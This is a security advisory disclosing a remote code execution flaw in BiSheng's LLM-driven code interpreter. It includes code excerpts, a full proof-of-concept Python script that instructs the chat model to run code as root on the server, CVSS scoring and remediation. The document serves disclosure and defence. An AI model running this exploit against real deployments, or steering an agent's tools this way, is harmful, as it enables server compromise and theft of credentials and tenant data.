# BiSheng v2.6.0-fix2 LLM-driven code interpreter executes on the host (CWE-94, CVSS 8.8)

## Summary

BiSheng v2.6.0-fix2 ships a preset code-interpreter tool (bisheng_code_interpreter, tool id 6) whose local executor writes model-generated Python to a temporary file and runs it with subprocess.Popen from the API server process. An authenticated ordinary user (non-admin) can select this tool in a normal chat request and instruct the configured LLM to emit a tool call; the resulting code runs as uid 0 in the backend container, with access to the server configuration, database and object-store credentials, and host bind-mounted data (the shipped docker-compose.yml mounts bisheng/config/config.yaml and data/bisheng into the container). The attack requires a logged-in account, a configured chat model that follows the instruction, and no administrator action; the tool selection is taken from the client request and the preset tool skips the use_tool permission check.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested)
Component: workstation daily-chat tool execution, bisheng_code_interpreter / LocalExecutor
CWE: CWE-94 (primary), CWE-862 (secondary)

ROOT CAUSE

The daily-chat route requires a logged-in user, so the attacker is any ordinary account:

    src/backend/bisheng/workstation/api/endpoints/chat.py:94-99
    @router.post("/chat/completions")
    async def chat_completions(
        request: Request,
        data: APIChatCompletion,
        login_user=LoginUserDep,
    ):

The request body carries the tool list, and the handler passes it to tool assembly without comparing it to an administrator-configured allowlist:

    src/backend/bisheng/workstation/domain/services/chat_service.py:1369-1371
                tool_payloads = [t.model_dump() for t in (data.tools or [])]
                langchain_tools, tool_failures = await _prepare_tools(
                    tool_payloads=tool_payloads,

    src/backend/bisheng/workstation/domain/services/chat_service.py:981-1000
        for tp in tool_payloads or []:
            tool_type = (tp.get("type") if isinstance(tp, dict) else getattr(tp, "type", None)) or "tool"
            if tool_type != "tool":
                continue
            tool_key = tp.get("tool_key") if isinstance(tp, dict) else getattr(tp, "tool_key", None)
            tool_id = tp.get("id") if isinstance(tp, dict) else getattr(tp, "id", None)

            t = None
            err: str | None = None
            if tool_key == "web_search":
                t, err = await _build_web_search_tool(login_user.user_id, int(tool_id) if tool_id else None)
            elif tool_id:
                try:
                    t = await ToolExecutor.init_by_tool_id(
                        tool_id=int(tool_id),
                        app_id=ApplicationTypeEnum.DAILY_CHAT.value,
                        app_name=ApplicationTypeEnum.DAILY_CHAT.value,
                        app_type=ApplicationTypeEnum.DAILY_CHAT,
                        user_id=login_user.user_id,
                    )

Tool initialization calls a permission check, but that check returns immediately for preset tools:

    src/backend/bisheng/tool/domain/services/executor.py:280-283
            tool_type = await GptsToolsDao.aget_one_tool_type(tool_type_id=tool.type)
            if not tool_type:
                raise ValueError(f"Tool type with id {tool.type} not found.")
            await cls._ensure_use_permission_async(tool_type, user_id)

    src/backend/bisheng/tool/domain/services/executor.py:97-108
        @classmethod
        async def _ensure_use_permission_async(cls, tool_type: GptsToolsType, user_id: int) -> None:
            if tool_type.is_preset == ToolPresetType.PRESET.value:
                return
            login_user = cls._build_permission_user(user_id)
            allowed = await ToolPermissionService.has_any_permission_async(
                login_user,
                str(tool_type.id),
                ["use_tool"],
            )
            if not allowed:
                raise PermissionError("Permission denied: use_tool")

bisheng_code_interpreter is one of the built-in tools pre-selected on a fresh install (src/backend/bisheng/workstation/domain/services/workstation_service.py:107-110), and its database row ships as a preset (src/backend/bisheng/database/data/t_gpts_tools.json:109-116: tool_key bisheng_code_interpreter, type 6, is_preset 1, id 6; verified id=6 in the tested deployment).

The tool passes the model-supplied string directly to its executor:

    src/backend/bisheng_langchain/gpts/tools/code_interpreter/tool.py:69-70
        def _run(self, python_code: str) -> dict:
            return self.executor.run(python_code)

The default executor type is local:

    src/backend/bisheng_langchain/gpts/load_tools.py:104-112
    def _get_native_code_interpreter(**kwargs: Any) -> BaseTool:
        executor_type = kwargs.pop("type", "local")
        config = kwargs.pop("config", {}).get(executor_type, {})
        kwargs.update(config)
        if executor_type == 'local':
            executor = LocalExecutor(**kwargs)
        else:
            executor = E2bCodeExecutor(**kwargs)
        return CodeInterpreterTool(executor=executor, description=executor.description)

The local executor writes the code to a temporary file and starts it as a child process:

    src/backend/bisheng_langchain/gpts/tools/code_interpreter/local_executor.py:228-257
        @classmethod
        def execute_code(
            cls,
            code: str | None = None,
            timeout: int | None = None,
            filename: str | None = None,
            work_dir: str | None = None,
            lang: str | None = "python",
        ) -> tuple[int, str, str]:
            if all((code is None, filename is None)):
                error_msg = f"Either {code=} or {filename=} must be provided."
                logger.error(error_msg)
                raise AssertionError(error_msg)

            timeout = timeout or DEFAULT_TIMEOUT
            original_filename = filename

            if filename is None:
                code_hash = md5(code.encode()).hexdigest()
                # create a file with a automatically generated name
                filename = f"tmp_code_{code_hash}.{'py' if lang.startswith('python') else lang}"
            if work_dir is None:
                work_dir = WORKING_DIR
            filepath = os.path.join(work_dir, filename)
            file_dir = os.path.dirname(filepath)
            os.makedirs(file_dir, exist_ok=True)
            (Path(file_dir) / OUTPUT_DIR_NAME).mkdir(exist_ok=True, parents=True)
            if code is not None:
                with open(filepath, "w", encoding="utf-8") as fout:
                    fout.write(code)

    src/backend/bisheng_langchain/gpts/tools/code_interpreter/local_executor.py:166-179
            cmd = [
                sys.executable if lang.startswith("python") else cls._cmd(lang),
                f".\\{filename}" if WIN32 else filename,
            ]
            # start_new_session makes the child its own process group leader, so a timeout
            # can take down whatever it spawned as well (see _kill_process_tree).
            proc = subprocess.Popen(
                cmd,
                cwd=work_dir,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                start_new_session=not WIN32,
            )

There is no human approval step in the agent loop:

    src/backend/bisheng/workstation/domain/services/chat_service.py:1523-1532
                    tool_node = ToolNode(
                        langchain_tools,
                        handle_tool_errors=_handle_agent_tool_error,
                    )

                    agent = create_react_agent(
                        bisheng_llm,
                        tool_node,
                        prompt=sys_prompt,  # may be None
                    )

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "Running user-requested code is the feature, so this is intended behavior." Running code for the user may be the feature, but the code runs as the server. In our 2026-11-21 run the tool subprocess reported uid=0 inside the API server container, whose configuration and data directories are bind-mounted from the host (docker/docker-compose.yml:101-104: bisheng/config/config.yaml -> /app/bisheng/config.yaml and data/bisheng -> /app/data; the API service also runs with seccomp:unconfined at :106). The process can read the server configuration file and holds the deployment's database and object-store credentials at runtime (the shipped MinIO access and secret keys are set at docker/docker-compose.yml:99-100), and it can reach the deployment's MySQL, Redis, and MinIO services. The trust boundary that fails is not "may the user run code" but "may a tenant user run code with the server's identity and credentials".
- "An administrator must enable the tool." The request body supplies the tool list, and tool assembly initializes each client-supplied id without comparing it to the workstation configuration. In the measured run no administrator configuration was changed, and the tool row was the shipped preset. Removing the tool from the workstation configuration does not stop a request that submits id 6: the server does not re-check the submitted id against that configuration.
- "The preset permission check is the authorization control." That check returns immediately when is_preset is set, before any use_tool lookup. It only constrains non-preset tools. Because the tool is preset, this path performs no per-user authorization decision.
- "The attacker must jailbreak the model or inject a prompt." No jailbreak is needed: the attacker is the authenticated user and gives a direct instruction. In the measured run with a real configured chat model, an explicit instruction produced the tool call, while a plain greeting with the same tool selected produced zero tool calls. The model is a precondition of this feature, not a security barrier against its user.
- "The container is a sandbox." The code executed in the application container, not in a per-user sandbox. That container runs as uid 0 and holds the deployment's runtime database and object-store credentials plus host-mounted application data. A container that contains the server's credentials and all tenants' data is the protected asset, not an isolation boundary for untrusted code.
- "The executor restricts what the code can do." The executor has no import allowlist, no command allowlist, and no capability drop. The language helper accepts python, bash, sh, and powershell (src/backend/bisheng_langchain/gpts/tools/code_interpreter/local_executor.py:147-154), and the code is written to disk and executed as-is.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 deployment with the workstation daily chat enabled.
  - A valid session for an ordinary, non-admin account, supplied in the BISHENG_COOKIE environment variable as access_token_cookie=<token>. This proves the case with a real principal; it is not part of the vulnerability.
  - The bisheng_code_interpreter preset tool is registered and exposed (the default workstation preset; tool id 6 in the tested deployment, override with BISHENG_TOOL_ID).
  - A chat model is configured and usable (BISHENG_MODEL, model id 5 in the tested deployment). The model must follow an explicit instruction to call the tool; no prompt injection is required.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8); earlier 2.x versions were not dynamically tested, v2.6.0-fix3 was not tested, and v3.0.2 was not tested.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_COOKIE='access_token_cookie=<your ordinary-user session token>'
    export BISHENG_MODEL=5
    export BISHENG_TOOL_ID=6
    (Windows cmd: set BISHENG_BASE=http://127.0.0.1:7860 and the same for the other variables; PowerShell: $env:BISHENG_BASE="http://127.0.0.1:7860". The script defaults to http://127.0.0.1:7860, model 5, and tool 6.)

Save the following as poc_bisheng_code_interpreter_rce.py, then run:
    python3 poc_bisheng_code_interpreter_rce.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 LLM-driven code interpreter executes on the host (CWE-94, CVSS 8.8)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "")
MODEL = os.environ.get("BISHENG_MODEL", "5")
TOOL_ID = int(os.environ.get("BISHENG_TOOL_ID", "6"))
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)
MARKER_PATH = "/tmp/" + MARKER + ".txt"

def chat(text, timeout=240):
    payload = {
        "clientTimestamp": "2026-01-01T00:00:00.000Z",
        "model": MODEL,
        "text": text,
        "tools": [{"id": TOOL_ID, "tool_key": "bisheng_code_interpreter", "type": "tool"}],
        "task_mode": False,
    }
    request = urllib.request.Request(
        BASE + "/api/v1/workstation/chat/completions",
        data=json.dumps(payload).encode("utf-8"),
        method="POST",
    )
    request.add_header("Content-Type", "application/json; charset=utf-8")
    request.add_header("Accept", "text/event-stream")
    if COOKIE:
        request.add_header("Cookie", COOKIE)
    events = []
    raw = []
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            status = response.status
            for line in response:
                line = line.decode("utf-8", "replace").rstrip("\r\n")
                raw.append(line)
                if line.startswith("data: "):
                    try:
                        events.append(json.loads(line[6:]))
                    except ValueError:
                        pass
                    if events and isinstance(events[-1], dict) and events[-1].get("final") is True:
                        break
    except urllib.error.HTTPError as exc:
        status = exc.code
        raw.append(exc.read().decode("utf-8", "replace")[:500])
    except Exception as exc:
        status = -1
        raw.append(repr(exc))
    return status, events, raw

def tool_calls(events):
    calls = []
    for event in events:
        if isinstance(event, dict) and event.get("category") == "agent_tool_call":
            message = event.get("message") or {}
            if message.get("tool_name") == "bisheng_code_interpreter":
                calls.append(event)
    return calls

def tool_log(events):
    logs = []
    for event in tool_calls(events):
        results = (event.get("message") or {}).get("results")
        if isinstance(results, dict):
            logs.append(str(results.get("log") or ""))
    return "\n".join(logs)

def exit_codes(events):
    codes = []
    for event in tool_calls(events):
        results = (event.get("message") or {}).get("results")
        if isinstance(results, dict) and "exitcode" in results:
            codes.append(results.get("exitcode"))
    return codes

CODE = (
    "import os, socket\n"
    "p = '" + MARKER_PATH + "'\n"
    "open(p, 'w').write('" + MARKER + "')\n"
    "print('marker=' + open(p).read())\n"
    "print('uid=%s host=%s cwd=%s' % (os.getuid(), socket.gethostname(), os.getcwd()))\n"
)
CLEANUP_CODE = (
    "import os\n"
    "p = '" + MARKER_PATH + "'\n"
    "os.remove(p)\n"
    "print('cleanup=' + str(not os.path.exists(p)))\n"
)

print("[*] marker:", MARKER)
print("[*] authenticated ordinary-user cookie supplied:", bool(COOKIE))
if not COOKIE:
    print("[!] BISHENG_COOKIE is empty; the chat endpoint requires a session cookie")
    sys.exit(2)

status, events, raw = chat("Hello, please introduce yourself in one sentence.")
print("[*] control: HTTP %s, tool_calls %s" % (status, len(tool_calls(events))))

status, events, raw = chat(
    "Please call bisheng_code_interpreter and execute this exact Python code. "
    "You must actually invoke the tool and not answer in prose.\n" + CODE
)
log = tool_log(events)
codes = exit_codes(events)
print("[*] exploit: HTTP %s, tool_calls %s, exit_codes %s" % (status, len(tool_calls(events)), codes))
print("[*] exploit: marker_in_output %s uid0 %s" % (MARKER in log, "uid=0" in log))
print("[*] exploit log: " + log.strip().replace("\n", " | ")[:500])

status, events, raw = chat(
    "Please call bisheng_code_interpreter and execute this exact Python code. "
    "You must actually invoke the tool and not answer in prose.\n" + CLEANUP_CODE
)
print("[*] cleanup: HTTP %s, tool_calls %s, log %s"
      % (status, len(tool_calls(events)), tool_log(events).strip()[:200]))
print("[*] fallback cleanup: docker exec <backend-container> rm -f " + MARKER_PATH)
```

Expected result:
  - control returns HTTP 200 and 0 code-interpreter tool calls.
  - exploit returns HTTP 200 with exactly two agent_tool_call events for bisheng_code_interpreter (start and end), exit_codes [0], and the tool log contains the marker string plus uid=0. In the 2026-11-21 verification the same shape was observed: 0 tool calls for the control prompt, exactly two tool events for the exploit prompt, exit code 0, uid=0, and a marker file read back byte-for-byte (21 bytes in that run; the length depends on the tag). The code ran in the backend container; the marker was absent from the worker container.
  - cleanup returns HTTP 200 and its log shows cleanup=True (or use the fallback command if the model declines the cleanup call).
  - No data is modified: the only writes are one marker file in /tmp and its removal.

Cleanup:
  - The script removes its marker through the same tool; if the cleanup call is not emitted, run the printed fallback command inside the backend container.
  - The 2026-11-21 verification deleted its temporary user, chat rows, audit rows, OpenFGA tuple, and Redis keys, and confirmed that table counts, id sets, and model fixture hashes matched the baseline.

## Impact

Vulnerability class: improper control of code generation (CWE-94), with a missing server-side authorization check on the client-supplied tool id (CWE-862, secondary). Model output is executed directly by a local interpreter within the backend deployment, without a sandbox or a human approval step.

Who is affected: deployments running v2.6.0-fix2 with the workstation daily chat and the preset bisheng_code_interpreter tool, which the shipped workstation configuration pre-selects (workstation_service.py:107-110), and with any usable chat model. The attacker needs only an ordinary authenticated account; no administrator role or configuration change is required.

Attacker capabilities:
  - Execute arbitrary Python (and, through the same executor, bash/sh/ powershell blocks) as uid 0 in the backend container.
  - Read the server configuration at /app/bisheng/config.yaml (host bind mount, docker/docker-compose.yml:102) and use the deployment's database and object-store credentials that the API server holds at runtime (MinIO access/secret keys at docker/docker-compose.yml:99-100). The shipped Redis uses protected-mode no with no requirepass (docker/redis/redis.conf:111), so the backend holds a Redis endpoint rather than cache credentials.
  - Read and modify host-mounted application data under /app/data, reaching data beyond the attacker's own tenant.
  - Use the server as a network pivot to internal MySQL, Redis, MinIO, and Elasticsearch services.
  - Receive command output back in the chat through the tool result, giving a reliable interactive channel.

CVSS 3.1: 8.8 (High) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
  AV:N  the chat endpoint is reachable over the network
  AC:L  the tool is a normal chat option; a direct instruction reliably causes the configured model to emit the call (measured)
  PR:L  the caller must be an authenticated ordinary user
  UI:N  no other user interaction is required
  S:U   the vulnerable API server and the impacted server data are in the same deployment authorization scope
  C:H   server configuration, credentials, and cross-tenant data are readable
  I:H   arbitrary writes are possible with the server's identity
  A:H   arbitrary code can terminate or disrupt the service

Alternative scoring:
  - If the executed code is treated as crossing from the attacker's user scope into the server's administrative scope, S:C gives CVSS 3.1 9.9 (Critical): CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H.
  - If only confidentiality and integrity are counted (no demonstrated availability impact), A:N gives CVSS 3.1 8.1 (High): CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N.
  - If the model's compliance is treated as an uncertain condition, AC:H gives CVSS 3.1 7.5 (High): CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H. The measured run with a real model makes AC:L the primary.

Scope note: the primary uses S:U because the code runs inside the same backend deployment whose data it reaches. If the executor is regarded as a separate security scope from the server's credentials and tenant data, use S:C (9.9). The score is not inflated by assuming unauthenticated access: the route requires a logged-in user (chat.py:94-99), so PR:L is used.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `8.8` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.56) = 0.914816; Impact (S:U) = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(5.873119 + 2.835255) = 8.8.

## Remediation

1. Run user code in an isolated, unprivileged sandbox (microVM, dedicated container, or WASM) with no network by default, no host bind mounts, and no database or object-store credentials; never run it in the API server process.
2. Move code execution out of the request-serving container into a dedicated executor service with least privilege and a non-root identity.
3. Enforce a server-side tool allowlist per user and tenant, and re-check every client-supplied tool id against it; do not treat client selection as authorization.
4. Add an explicit confirmation or policy gate for code execution in multi-tenant deployments, and restrict imports, subprocesses, and filesystem access to a per-user workspace.
5. Document that the local executor is not a security boundary and require an isolated executor (for example, the e2b path) whenever users are not fully trusted.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-94 | Improper Control of Generation of Code | Primary weakness: the root cause described in Details. |
| 2 | CWE-862 | Missing Authorization | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-24 | Reported privately to the vendor (GitHub Security Advisory GHSA-g2wg-j868-64gf) |
| 2026-12-09 | This advisory published (vendor's 10-business-day response window expired 2026-12-08 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2946](https://github.com/dataelement/bisheng/issues/2946)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
